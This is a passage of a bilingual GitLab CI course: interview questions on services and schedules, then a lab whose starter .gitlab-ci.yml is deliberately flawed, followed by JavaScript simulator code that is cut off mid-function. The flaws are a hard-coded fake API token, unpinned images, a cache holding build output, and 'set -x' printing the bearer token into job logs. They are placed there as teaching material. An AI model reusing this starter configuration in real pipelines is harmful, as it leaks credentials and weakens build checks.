<li><code>timeout</code> và <code>interruptible</code> đặt trong template chung (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-3-tai-su-dung">bài 7.3</a>); job deploy có <code>resource_group</code> và duyệt tay (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</li>
<li>Việc hay giao cho intern: "test đỏ lúc được lúc không" (thường là thiếu chờ CSDL), "thêm timeout cho job treo", "lịch đêm sao không chạy".</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ul>
<li><strong>Intern/fresher — "Test cần PostgreSQL, trong GitLab CI bạn làm sao?"</strong> Trả lời mẫu: khai <code>services</code> với ảnh ghim phiên bản, gọi bằng tên máy hoặc alias, chờ CSDL sẵn sàng rồi chạy migration và test. Hỏi tiếp: "Vì sao runner đã chờ mà vẫn phải chờ?" (runner chỉ kiểm cổng). Lỗi hay gặp: nối vào <code>localhost</code>.</li>
<li><strong>Intern/fresher — "Lịch đêm không chạy, bạn kiểm gì?"</strong> Trả lời mẫu: lịch còn Active không, chủ lịch còn trong project không, múi giờ, <code>workflow:rules</code> có lọc mất nguồn <code>schedule</code> không. Hỏi tiếp: "Sao không có thông báo đỏ?" (không có pipeline thì không có gì để đỏ). Lỗi hay gặp: chỉ đi đọc log job.</li>
<li><strong>1–2 năm — "Huỷ pipeline cũ thế nào mà không cắt ngang deploy?"</strong> Trả lời mẫu: test để <code>interruptible: true</code>, deploy để <code>false</code>, chọn <code>on_new_commit</code>, thêm <code>resource_group</code>. Hỏi tiếp: "conservative khác interruptible chỗ nào?" Lỗi hay gặp: tưởng mặc định đã ngắt được.</li>
<li><strong>3 năm trở lên — "Cho hệ thống khác kích hoạt deploy, thiết kế ra sao?"</strong> Trả lời mẫu: quyền hẹp nhất (trigger token hoặc job token có allowlist), nhánh bảo vệ, environment cần duyệt, ghi lại ai gọi, thu hồi được, gọi hai lần không gây hại. Hỏi tiếp: "Gọi trùng thì sao?" Lỗi hay gặp: đưa access token quyền <code>api</code> của một cá nhân cho máy khác dùng.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>03-cho-db.mjs</code>. Đổi <code>4</code> thành <code>2</code> ở dòng "CSDL lên sau vài giây", đoán output trước rồi chạy.</li>
<li>Thêm vào cuối <code>lich.yml</code> dòng <code>- { ten: thu sau, cron: '3 23 * * 5', mui: 7 }</code>, đoán giờ UTC và nhịp nhặt, rồi chạy <code>04-lich.mjs</code>.</li>
<li>Trong <code>labflow.gitlab-ci.yml</code>, đổi <code>interruptible: false</code> của <code>deploy-thu</code> thành <code>true</code>, đoán dòng "đang deploy" ở chế độ <code>conservative</code>, chạy <code>06-huy.mjs</code>, rồi đổi lại.</li>
<li>Làm mục A của "Chạy thử từng bước trên GitLab của bạn".</li>
</ol><p><strong>Đạt khi:</strong> bước 1 in "CSDL sẵn sàng ở lần thử thứ 2"; bước 2 in "T6 16:03 UTC" và "T6 23:05"; bước 3 dòng đó in <code>huỷ [deploy-thu]</code> (đúng thứ bạn không muốn); bước 4 job <code>test-tich-hop</code> xanh.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">service container (container dịch vụ)</span><span class="v">Container phụ chạy cạnh job, ví dụ CSDL, mất khi job xong.</span></div>
<div class="kv"><span class="k">alias (bí danh)</span><span class="v">Tên máy thêm để job gọi service.</span></div>
<div class="kv"><span class="k">integration test (test tích hợp)</span><span class="v">Test mã cùng với dịch vụ thật bên cạnh.</span></div>
<div class="kv"><span class="k">pipeline schedule (lịch chạy pipeline)</span><span class="v">Cron khai trong GitLab, chạy bằng quyền chủ lịch.</span></div>
<div class="kv"><span class="k">trigger token (mã gọi pipeline)</span><span class="v">Bí mật cho hệ thống khác tạo pipeline qua HTTP.</span></div>
<div class="kv"><span class="k">retry / timeout (chạy lại / hạn giờ)</span><span class="v">Số lần làm lại và thời gian tối đa của job.</span></div>
<div class="kv"><span class="k">interruptible (ngắt được)</span><span class="v">Job được phép bị huỷ khi có commit mới hơn.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li><code>services:</code> cho job một CSDL riêng, gọi bằng tên máy hoặc alias; executor shell không hỗ trợ.</li>
<li>Runner chỉ kiểm cổng; job tự chờ CSDL sẵn sàng bằng vòng lặp có giới hạn.</li>
<li>Lịch nằm ở Pipeline schedules, chạy bằng quyền chủ lịch, theo múi giờ bạn chọn, và có thể im lặng ngừng chạy.</li>
<li>Trigger token là bí mật thật: tạo được pipeline thì có thể kéo theo deploy.</li>
<li><code>timeout</code> để job treo không giữ runner; <code>retry</code> chỉ cho lỗi hạ tầng.</li>
<li>Huỷ pipeline cũ cần thiết lập của project và <code>interruptible: true</code>; deploy thì không cho ngắt.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/services/" target="_blank" rel="noopener">
  <span class="lc-ico">🧩</span>
  <span class="lc-body"><span class="lc-title">GitLab — Services</span><span class="lc-sub">Luật đặt tên máy, biến vào service, cách runner chờ và cách soi log service.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/schedules/" target="_blank" rel="noopener">
  <span class="lc-ico">⏰</span>
  <span class="lc-body"><span class="lc-title">GitLab — Scheduled pipelines</span><span class="lc-sub">Chủ lịch, quyền, lịch bị Inactive và cách nhận lại.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/triggers/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — Trigger pipelines with the API</span><span class="lc-sub">Tạo, dùng và thu hồi trigger token; webhook và TRIGGER_PAYLOAD.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax</span><span class="lc-sub">Tra retry, timeout, interruptible, workflow:auto_cancel, resource_group.</span></span>
</a>
<a class="link-card" href="https://about.gitlab.com/blog/2017/02/10/postmortem-of-database-outage-of-january-31/" target="_blank" rel="noopener">
  <span class="lc-ico">🧯</span>
  <span class="lc-body"><span class="lc-title">GitLab — Postmortem 31/01/2017</span><span class="lc-sub">Vì sao việc chạy nền "tưởng là đang chạy" cần được kiểm tra thật.</span></span>
</a>
</div>
`,
    },
    {
      title: "7.6 — 🧪 Lab 7: Faster pipeline, gates intact|||7.6 — 🧪 Lab 7: Pipeline nhanh hơn mà vẫn chặn được",
      slug: "jgc-7-6-lab",
      type: "EXERCISE",
      isFreePreview: true,
      description: "Tối ưu một .gitlab-ci.yml của LabFlow bằng needs, parallel, cache, artifact, mẫu dùng chung và biến an toàn, chấm thang 10, rồi làm Mốc dự án 7.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 7 · Lesson 7.6 · Lab and project milestone 7</span>
<h2>A faster pipeline is only worth it if it still stops a broken build</h2>
<p class="lead">This lab folds all of Chapter 7 into one real task. You receive a LabFlow <code>.gitlab-ci.yml</code> that is slow, trusts the cache and prints a secret into the log. You make it faster without dropping a single check, grade it with a program out of 10, push it to your own GitLab and finish project milestone 7.</p>
<p><strong>You need:</strong> the lab built in <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (the <code>jgc-lab</code> folder with <code>labflow</code> and <code>js-yaml</code>, a library that reads YAML files), Node 22 or newer, npm, bash, curl, and <code>shellcheck</code> (a shell script checker; <strong>only needed for <code>04-kiem.mjs</code></strong> in the solution section; install with <code>brew install shellcheck</code> on macOS or <code>sudo apt install shellcheck</code> on Ubuntu/WSL). Local grading needs no Docker and no GitLab. On Windows, work inside WSL (Linux running inside Windows).</p>
<div class="callout ok"><p>↪ Already learned in <a href="/courses/github-actions/learn?lessonSlug=ga-7-1-duong-toi-han">GitHub Actions 7.1 — the critical path</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-2-2-needs">2.2 — needs</a>: total time is set by the longest chain of dependent jobs, and a dependency arrow is both an order and a gate. This lab does not teach that again; it makes you apply it in GitLab.</p></div>

<h3>Context: "the pipeline is too slow, please tune it"</h3>
<p>A hypothetical scene. In your first internship week your mentor writes: "The LabFlow pipeline takes forever. Sometimes the product check says a file is missing, and a retry fixes it. Every branch push deploys to staging. Can you look?" Staging is a production-like environment that sits before production.</p>
<p><strong>An analogy:</strong> a kitchen wants dishes out faster. The right way is to cook independent dishes at the same time. The wrong way is to skip tasting. Both get food out sooner, but only one is still usable.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Measure today</span><span class="lz-d">Simulate the timing and turn each check red in turn.</span></div><div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Catch the cache</span><span class="lz-d">Really run the job commands on two "machines".</span></div><div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix and grade</span><span class="lz-d">Ten criteria, one point each.</span></div><div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Real GitLab</span><span class="lz-d">Protected variable, test branch, merge request, schedule.</span></div></div>

<h3>Chapter 7 map: five lessons become ten criteria</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">7.1</span><div class="lz-nbody"><div class="lz-ntitle">needs, parallel, matrix</div><div class="lz-nsub">A job starts as soon as what it needs is done; one job becomes several copies → criteria 2, 3, 4.</div></div></div><div class="lz-node"><span class="lz-badge">7.2</span><div class="lz-nbody"><div class="lz-ntitle">cache and artifacts</div><div class="lz-nsub">If deleting it only slows you down, cache it; if deleting it breaks things, use artifacts → 5, 10.</div></div></div><div class="lz-node"><span class="lz-badge">7.3</span><div class="lz-nbody"><div class="lz-ntitle">include, extends</div><div class="lz-nsub">Shared parts live in one place; extends merges deeply → 1.</div></div></div><div class="lz-node"><span class="lz-badge">7.4</span><div class="lz-nbody"><div class="lz-ntitle">CI/CD variables</div><div class="lz-nsub">Protected, environment scope, never printed → 7.</div></div></div><div class="lz-node"><span class="lz-badge">7.5</span><div class="lz-nbody"><div class="lz-ntitle">services, schedules, retry, interrupt</div><div class="lz-nsub">A throwaway database, a deploy nobody cuts in half → 6, 8, 9.</div></div></div></div>

<h3>The task and its requirements</h3>
<p>Edit a copy called <code>ban-cua-toi.gitlab-ci.yml</code> ("my version"). Keep the six job names: <code>lint</code> (syntax check), <code>test</code>, <code>tich-hop</code> (integration test, run against a real database), <code>build</code>, <code>smoke</code> (smoke test: call a few URLs to see the app is alive), <code>deploy-staging</code>. Do not edit the <code>.mjs</code> files, <code>phut.json</code> or <code>kho-bien.yml</code> to get through.</p>
<ol>
<li>The shared part of the Node jobs lives in a template file <code>ci/mau-node.yml</code>, pulled in with <code>include</code>; <code>lint</code>, <code>test</code>, <code>build</code> use <code>extends</code>.</li>
<li>The pipeline of a push to <code>main</code> finishes within 9 minutes using the assumed numbers in <code>phut.json</code>.</li>
<li>If any check (<code>lint</code>, <code>test</code>, <code>tich-hop</code>, <code>smoke</code>) is red, <code>deploy-staging</code> does not run.</li>
<li><code>test</code> is split with <code>parallel</code> and each test file runs exactly once; <code>lint</code> uses <code>parallel:matrix</code> (copies a job over a list of values) to check both <code>src</code> and <code>test</code>.</li>
<li>The cache holds only <code>.npm/</code>, keyed by <code>package-lock.json</code>; <code>dist/</code> travels as an artifact with an expiry. Delete the cache and everything is still correct.</li>
<li><code>tich-hop</code> uses a version-pinned PostgreSQL service and waits on a condition, not a blind <code>sleep</code>.</li>
<li><code>API_TOKEN</code> is not in the YAML; <code>deploy-staging</code> belongs to the <code>staging</code> environment, fails when the token is missing, and never prints the token, not even its length.</li>
<li>Each action creates exactly one pipeline; only a push to <code>main</code> has <code>deploy-staging</code>; every pipeline has all four checks.</li>
<li>Every job has a <code>timeout</code>; only <code>deploy-staging</code> is not interruptible and it queues with <code>resource_group</code>; <code>retry</code> never repeats a script failure.</li>
<li>Broken code turns the pipeline red, and the JUnit test report (an XML format for test results) survives a red run.</li>
</ol>

<h3>Starter code</h3>
<p>Every value is fake. First create the folder and the <em>lockfile</em> (the file recording the exact version of each library):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# run inside jgc-lab (it has labflow and js-yaml from lesson 0.1)
set -euo pipefail
mkdir -p b76/ci
if [ ! -f labflow/package-lock.json ]; then
  # LabFlow has no libraries yet: this only writes the lockfile, downloads nothing
  (cd labflow &amp;&amp; npm install --package-lock-only --offline --no-audit --no-fund)
fi
ls labflow/package-lock.json</code></pre>
<div class="callout warn"><p><strong>On your machine you should see:</strong> the last line prints <code>labflow/package-lock.json</code>. The authoring machine ran this script on a copy of LabFlow and got that file.</p></div>
<p>Save the files below into <code>jgc-lab/b76</code> (each name is given before its block). The first, <code>ban-giao.gitlab-ci.yml</code> ("the handover"), is what you must fix:</p>
<pre><code class="language-yaml">stages: [kiem, build, thu, deploy]

variables:
  API_TOKEN: "gia-tri-gia-viet-trong-yaml"

default:
  image: node:22
  tags: [jgc-lab]
  retry: 2
  cache:
    key: $CI_COMMIT_REF_SLUG
    paths: [.npm/, dist/]

.node: &amp;node
  before_script:
    - npm ci --cache .npm --prefer-offline

lint:
  &lt;&lt;: *node
  stage: kiem
  script:
    - node --check src/server.mjs

test:
  &lt;&lt;: *node
  stage: kiem
  parallel: 2
  script:
    - node --test

tich-hop:
  stage: kiem
  image: postgres:latest
  services:
    - name: postgres:latest
      alias: db
  variables:
    POSTGRES_DB: labflow_test
    POSTGRES_USER: labflow
    POSTGRES_HOST_AUTH_METHOD: trust
    DATABASE_URL: postgresql://labflow@db:5432/labflow_test
  script:
    - sleep 10
    - psql "$DATABASE_URL" -v ON_ERROR_STOP=1 -f ci/tich-hop.sql

build:
  &lt;&lt;: *node
  stage: build
  script:
    - mkdir -p dist/ci
    - cp -r src package.json dist/
    - cp ci/smoke.sh dist/ci/

smoke:
  stage: thu
  script:
    - bash dist/ci/smoke.sh

deploy-staging:
  stage: deploy
  script:
    - set -x
    - echo "deploy staging $CI_COMMIT_SHORT_SHA"
    - AUTH="Authorization Bearer $API_TOKEN"</code></pre>
<div class="callout danger"><p><strong>The leak is in the <code>deploy-staging</code> job.</strong> <code>set -x</code> makes bash print every command <em>after the variables have been substituted</em>, so the line <code>AUTH="Authorization Bearer $API_TOKEN"</code> shows the whole token in the log (↪ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">lesson 7.4</a>). For example, with the fake token <code>gia-tri-gia</code>, bash prints:</p><pre><code class="language-text">+ AUTH='Authorization Bearer gia-tri-gia'</code></pre></div>
<p><code>kho-bien.yml</code> plays the project's Variables page. <code>nhanh_bao_ve</code> lists the protected branches:</p>
<pre><code class="language-yaml"># Data for the grader, NOT a GitLab file. On real GitLab: Settings -&gt; CI/CD -&gt; Variables
nhanh_bao_ve: [main]
bien:
  - key: API_TOKEN
    value: gia-tri-gia-staging-0001
    protected: true
    scope: staging</code></pre>
<p><code>phut.json</code> holds the <strong>assumed</strong> duration of each job in minutes, used to compare ways of arranging jobs:</p>
<pre><code class="language-json">{ "lint": 2, "test": 6, "tich-hop": 5, "build": 3, "smoke": 2, "deploy-staging": 2 }</code></pre>
<p><code>phong.test.mjs</code> is a second test file, so there are two files to split:</p>
<pre><code class="language-javascript">import { test } from 'node:test';
import assert from 'node:assert/strict';
import { trungLich } from '../src/dat-phong.mjs';

test('khác phòng thì không bao giờ trùng', () =&gt; {
  assert.equal(trungLich({ phong: 'A1', tu: 7, den: 9 }, { phong: 'B2', tu: 7, den: 9 }), false);
});</code></pre>
<p><code>gitlab-gia.mjs</code> is the "fake GitLab". The authoring machine has neither GitLab nor GitLab Runner, so every pipeline result in this lab is a <strong>simulation</strong>. It keeps these rules: <code>include:local</code> (the main file wins), deep-merging <code>extends</code>, replaced arrays, <code>!reference</code>, <code>rules:if</code>, <code>needs</code> and <code>stages</code> order, <code>parallel</code>, Protected and scoped variables. It <em>ignores</em> <code>include</code> from other projects, <code>rules:changes</code>, tags, the permissions of whoever clicks and runner start-up time, and it treats merge request pipelines as unprotected. Copy it in; you do not need to understand every line yet.</p>
<pre><code class="language-javascript">// The "fake GitLab" of Lab 7. NOT GitLab: it keeps a few rules of Chapters 6 and 7.
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';

export const DONG_DAU = 'MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml';

// ---- reading YAML: !reference, include:local, extends
class ThamChieu { constructor(duong) { this.duong = duong; } }
const SCHEMA = yaml.DEFAULT_SCHEMA.extend([
  new yaml.Type('!reference', { kind: 'sequence', construct: (d) =&gt; new ThamChieu(d) }),
]);
export const docYaml = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'), { schema: SCHEMA });

const laBang = (x) =&gt; x !== null &amp;&amp; typeof x === 'object' &amp;&amp; !Array.isArray(x) &amp;&amp; !(x instanceof ThamChieu);
// Maps merge deeply; arrays and scalars are replaced by the later one
const gop = (a, b) =&gt; (laBang(a) &amp;&amp; laBang(b)
  ? Object.fromEntries([...new Set([...Object.keys(a), ...Object.keys(b)])]
    .map((k) =&gt; [k, k in b ? (k in a ? gop(a[k], b[k]) : b[k]) : a[k]]))
  : b);

const TOAN_CUC = ['stages', 'default', 'variables', 'workflow', 'include'];
const KE_THUA = ['image', 'tags', 'before_script', 'cache', 'interruptible', 'retry'];
// timeout in default: only since GitLab 19.6, behind a disabled feature flag =&gt; NOT inherited here

export function doc(tep) {
  let c = {};
  const goc = docYaml(tep);
  const includes = [goc.include ?? []].flat();
  for (const i of includes) {
    if (i.local) c = gop(c, docYaml(path.join(path.dirname(tep), i.local)));
  }
  c = gop(c, goc);                                   // the main file wins
  const traCuu = (x) =&gt; (x instanceof ThamChieu ? traCuu(x.duong.reduce((o, k) =&gt; o[k], c))
    : Array.isArray(x) ? x.flatMap((y) =&gt; [traCuu(y)].flat())
      : laBang(x) ? Object.fromEntries(Object.entries(x).map(([k, v]) =&gt; [k, traCuu(v)])) : x);
  const noi = (job) =&gt; {
    const cha = [job.extends ?? []].flat();
    const nen = cha.reduce((a, ten) =&gt; {
      if (!c[ten]) throw new Error(&#96;extends tới job không có: &#36;{ten}&#96;);
      return gop(a, noi(c[ten]));
    }, {});
    return gop(nen, job);
  };
  const jobs = {};
  for (const [ten, tho] of Object.entries(c)) {
    if (TOAN_CUC.includes(ten) || ten.startsWith('.')) continue;
    const job = traCuu(noi(tho));
    for (const k of KE_THUA) if (!(k in job) &amp;&amp; c.default?.[k] !== undefined) job[k] = traCuu(c.default[k]);
    job.variables = { ...c.variables, ...job.variables };
    jobs[ten] = { ...job, chaMe: [tho.extends ?? []].flat() };
  }
  return { includes, stages: c.stages ?? [], workflow: c.workflow, jobs };
}

// ---- rules:if (==, !=, &amp;&amp;, ||, a lone variable)
const dung = (bt, bien) =&gt; bt.split('||').some((ve) =&gt; ve.split('&amp;&amp;').every((phep) =&gt; {
  const m = phep.trim().match(/^&#92;$(&#92;w+)(?:&#92;s*(==|!=)&#92;s*(.+))?$/);
  if (!m) throw new Error(&#96;mô phỏng không đọc được: &#36;{phep.trim()}&#96;);
  const [, ten, toanTu, phai] = m;
  if (!toanTu) return Boolean(bien[ten]);
  const giaTri = phai.startsWith('$') ? bien[phai.slice(1)] : phai.slice(1, -1);
  return toanTu === '==' ? bien[ten] === giaTri : bien[ten] !== giaTri;
}));

const nen = { CI_DEFAULT_BRANCH: 'main' };
const day = (b, them) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_BRANCH: b, ...them });
const MR = { CI_OPEN_MERGE_REQUESTS: 'ban/labflow!1' };
export const SU_KIEN = {
  'push main': [day('main')],
  'push feat/a, chưa có MR': [day('feat/a')],
  'push feat/a, đang có MR': [day('feat/a', MR), { ...nen, CI_PIPELINE_SOURCE: 'merge_request_event', ...MR }],
  'lịch đêm trên main': [{ ...day('main'), CI_PIPELINE_SOURCE: 'schedule' }],
};

// null = no pipeline; otherwise: job name -&gt; job present
export function pipeline(c, bien) {
  if (c.workflow?.rules) {
    const l = c.workflow.rules.find((r) =&gt; !r.if || dung(r.if, bien));
    if (!l || l.when === 'never') return null;
  }
  const laMr = bien.CI_PIPELINE_SOURCE === 'merge_request_event';
  const jobs = {};
  for (const [ten, job] of Object.entries(c.jobs)) {
    if (!job.rules) { if (!laMr || c.workflow?.rules) jobs[ten] = job; continue; }
    const l = job.rules.find((r) =&gt; !r.if || dung(r.if, bien));
    if (l &amp;&amp; l.when !== 'never') jobs[ten] = { ...job, when: l.when ?? job.when };
  }
  return Object.keys(jobs).length ? jobs : null;
}

// ---- parallel and parallel:matrix: one job becomes several copies
export function cacBan(ten, job) {
  const p = job.parallel;
  if (!p) return [{ id: ten, ten, job, env: {}, soBan: 1 }];
  const bo = typeof p === 'number'
    ? Array.from({ length: p }, (_, i) =&gt; ({ CI_NODE_INDEX: String(i + 1), CI_NODE_TOTAL: String(p) }))
    : p.matrix.flatMap((truc) =&gt; Object.entries(truc).reduce(
      (ds, [k, v]) =&gt; ds.flatMap((d) =&gt; [v].flat().map((x) =&gt; ({ ...d, [k]: String(x) }))), [{}]));
  return bo.map((env, i) =&gt; ({
    id: typeof p === 'number' ? &#96;&#36;{ten} &#36;{i + 1}/&#36;{p}&#96; : &#96;&#36;{ten}: [&#36;{Object.values(env).join(', ')}]&#96;,
    ten, job, env, soBan: bo.length,
  }));
}

export const cacCan = (job) =&gt; job.needs?.map((n) =&gt; (typeof n === 'string' ? { job: n } : n));

// Whom does a job wait for? With needs: the named jobs. Without: every job of earlier stages.
export function phaiCho(c, jobs, ten) {
  const can = cacCan(jobs[ten]);
  if (can) {
    return can.filter((n) =&gt; {
      if (jobs[n.job]) return true;
      if (n.optional) return false;
      throw new Error(&#96;&#36;{ten} cần &#36;{n.job}, job này không có trong pipeline&#96;);
    }).map((n) =&gt; n.job);
  }
  const bac = c.stages.indexOf(jobs[ten].stage);
  return Object.keys(jobs).filter((t) =&gt; c.stages.indexOf(jobs[t].stage) &lt; bac);
}

// ---- scheduling: cho = jobs that can run at once; hong = jobs turned red on purpose
export function lich(c, jobs, phut, { cho = Infinity, hong = [] } = {}) {
  const chua = Object.entries(jobs).flatMap(([t, j]) =&gt; cacBan(t, j));
  const xong = {};                                   // job name -&gt; result of each copy
  const tongBan = (t) =&gt; cacBan(t, jobs[t]).length;
  let dang = [];
  let gio = 0;
  const daChay = new Set();
  while (chua.length || dang.length) {
    for (let i = 0; i &lt; chua.length; i += 1) {
      const u = chua[i];
      const truoc = phaiCho(c, jobs, u.ten);
      if (!truoc.every((t) =&gt; xong[t]?.length === tongBan(t))) continue;
      const duocDi = u.job.when === 'always' || truoc.every((t) =&gt; xong[t].every((k) =&gt; k === 'xanh'));
      if (duocDi &amp;&amp; dang.length &gt;= cho) continue;
      chua.splice(i, 1);
      i = -1;                                        // scan the queue again from the start
      if (!duocDi) { (xong[u.ten] ??= []).push('bỏ qua'); continue; }
      const chiaViec = u.soBan &gt; 1 &amp;&amp; (!u.env.CI_NODE_TOTAL || u.job.script.join(' ').includes('--test-shard'));
      daChay.add(u.ten);
      dang.push({ u, het: gio + phut[u.ten] / (chiaViec ? u.soBan : 1) });
    }
    if (!dang.length) {
      if (chua.length) throw new Error('các job chờ nhau thành vòng');
      break;
    }
    gio = Math.min(...dang.map((d) =&gt; d.het));
    for (const { u } of dang.filter((d) =&gt; d.het === gio)) {
      const do_ = hong.includes(u.ten) &amp;&amp; !u.job.allow_failure;
      (xong[u.ten] ??= []).push(do_ ? 'ĐỎ' : 'xanh');
    }
    dang = dang.filter((d) =&gt; d.het !== gio);
  }
  return { tong: gio, daChay };
}

// ---- variables reaching a job: YAML first, project variables override (if protected and scope allow)
export function bienCua(job, bienRef, kho) {
  const baoVe = bienRef.CI_PIPELINE_SOURCE !== 'merge_request_event'
    &amp;&amp; kho.nhanh_bao_ve.includes(bienRef.CI_COMMIT_BRANCH);
  const env = job.environment?.name ?? job.environment;
  const duAn = kho.bien.filter((b) =&gt; (!b.protected || baoVe) &amp;&amp; (b.scope === '*' || b.scope === env));
  return { ...job.variables, ...Object.fromEntries(duAn.map((b) =&gt; [b.key, b.value])) };
}</code></pre>
<p><code>chay-job.mjs</code> is the <strong>real execution</strong> part. Each job gets a new folder, like a clean machine: copy the code, restore the cache, then the artifacts, then bash runs the commands. It uses no container, does not run <code>after_script</code>, and skips jobs with <code>services</code> because they need PostgreSQL.</p>
<pre><code class="language-javascript">// REALLY runs before_script + script with bash. One new folder per job, like a clean machine.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { cacBan, cacCan, phaiCho, pipeline, bienCua, SU_KIEN } from './gitlab-gia.mjs';

const THEM_TEST = new URL('./phong.test.mjs', import.meta.url);

export const HONG = {
  logic: ['src/dat-phong.mjs', 'b.tu &lt; a.den', 'b.tu &lt;= a.den'],   // back-to-back bookings count as overlapping
  route: ['src/server.mjs', "'/api/phong'", "'/api/phong-cu'"],   // /api/phong becomes 404
  'cu-phap-src': ['src/server.mjs', "import http", ")( import http"],
  'cu-phap-test': ['test/dat-phong.test.mjs', "import { test }", ")( import { test }"],
};

function layMa(labflow, noi, hong) {                    // like the runner's "git clone" step
  for (const t of ['ci', 'src', 'test', 'package.json', 'package-lock.json']) {
    const nguon = path.join(labflow, t);
    if (!fs.existsSync(nguon)) throw new Error(&#96;thiếu &#36;{nguon}: chạy lenh-chuan-bi.sh trước&#96;);
    fs.cpSync(nguon, path.join(noi, t), { recursive: true });
  }
  fs.copyFileSync(THEM_TEST, path.join(noi, 'test/phong.test.mjs'));
  if (hong) {
    const [tep, cu, moi] = HONG[hong];
    const truoc = fs.readFileSync(path.join(noi, tep), 'utf8');
    if (!truoc.includes(cu)) throw new Error(&#96;&#36;{tep} không còn đoạn "&#36;{cu}": dùng labflow của bài 0.1&#96;);
    fs.writeFileSync(path.join(noi, tep), truoc.replace(cu, moi));
  }
  // marker: each test file that runs writes its name into the DAU_VET log
  for (const t of fs.readdirSync(path.join(noi, 'test'))) {
    fs.appendFileSync(path.join(noi, 'test', t),
      &#96;&#92;nimport soVet from 'node:fs';&#92;nsoVet.appendFileSync(process.env.DAU_VET, '&#36;{t}&#92;&#92;n');&#92;n&#96;);
  }
}

const chep = (tu, den, duong) =&gt; {
  for (const p of duong) {
    const nguon = path.join(tu, p);
    if (fs.existsSync(nguon)) fs.cpSync(nguon, path.join(den, p), { recursive: true });
  }
};

// One copy of a job. kho = folder playing the cache of ONE runner; tu = artifacts received
export function chayBan(u, { labflow, goc, hong, kho, tu = [], bien = {} }) {
  const noi = fs.mkdtempSync(path.join(goc, 'job-'));
  layMa(labflow, noi, hong);
  const cache = u.job.cache &amp;&amp; !Array.isArray(u.job.cache) ? u.job.cache : null;
  if (kho &amp;&amp; cache) chep(kho, noi, cache.paths);        // 1. restore the cache
  for (const a of tu) fs.cpSync(a, noi, { recursive: true });  // 2. then the artifacts
  const lenh = [...(u.job.before_script ?? []), ...u.job.script];
  const soVet = path.join(noi, '.dau-vet');
  const r = spawnSync('bash', ['--noprofile', '--norc', '-c', ['set -eo pipefail', ...lenh].join('&#92;n')], {
    cwd: noi, encoding: 'utf8', timeout: 15000,
    env: {
      PATH: process.env.PATH, HOME: goc, DAU_VET: soVet, PORT: '20441',
      npm_config_offline: 'true', npm_config_audit: 'false', npm_config_fund: 'false',
      npm_config_update_notifier: 'false', CI_COMMIT_SHORT_SHA: 'abc1234', ...bien, ...u.env,
    },
  });
  if (kho &amp;&amp; cache &amp;&amp; r.status === 0 &amp;&amp; cache.policy !== 'pull') chep(noi, kho, cache.paths);
  const a = u.job.artifacts;
  let goi = null;
  if (a &amp;&amp; (r.status === 0 || a.when === 'always')) {
    goi = fs.mkdtempSync(path.join(goc, 'goi-'));
    chep(noi, goi, [...(a.paths ?? []), ...[a.reports?.junit ?? []].flat()]);
  }
  return {
    id: u.id, ten: u.ten, ma: r.status ?? 'quá giờ', ra: r.stdout + r.stderr, goi,
    vet: fs.existsSync(soVet) ? fs.readFileSync(soVet, 'utf8').trim().split('&#92;n') : [],
  };
}

// The whole "push main" pipeline, cache treated as just cleared. Skips jobs with services (need PostgreSQL).
export function chayPipeline(c, { labflow, khoBien, hong }) {
  const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'lab7-'));
  try {
    const bienRef = SU_KIEN['push main'][0];
    const jobs = pipeline(c, bienRef) ?? {};
    const xong = {};
    const conLai = Object.keys(jobs);
    while (conLai.length) {
      const i = conLai.findIndex((t) =&gt; phaiCho(c, jobs, t).every((x) =&gt; xong[x]));
      if (i &lt; 0) throw new Error('các job chờ nhau thành vòng');
      const [ten] = conLai.splice(i, 1);
      const job = jobs[ten];
      const truoc = phaiCho(c, jobs, ten);
      if (job.services || truoc.some((t) =&gt; xong[t].some((k) =&gt; k.ma !== 0 &amp;&amp; k.ma !== 'không chạy'))) {
        xong[ten] = [{ ten, ma: 'không chạy', ra: '', vet: [] }];
        continue;
      }
      // where artifacts come from: needs (except artifacts: false) or all earlier stages; dependencies filters
      let tuAi = cacCan(job)?.filter((n) =&gt; n.artifacts !== false).map((n) =&gt; n.job) ?? truoc;
      if (job.dependencies) tuAi = tuAi.filter((t) =&gt; job.dependencies.includes(t));
      const tu = tuAi.flatMap((t) =&gt; (xong[t] ?? []).map((k) =&gt; k.goi).filter(Boolean));
      const khoCache = path.join(goc, &#96;cache-&#36;{Object.keys(xong).length}&#96;);   // always empty
      xong[ten] = cacBan(ten, job).map((u) =&gt; {
        const kq = chayBan(u, { labflow, goc, hong, kho: khoCache, tu, bien: bienCua(job, bienRef, khoBien) });
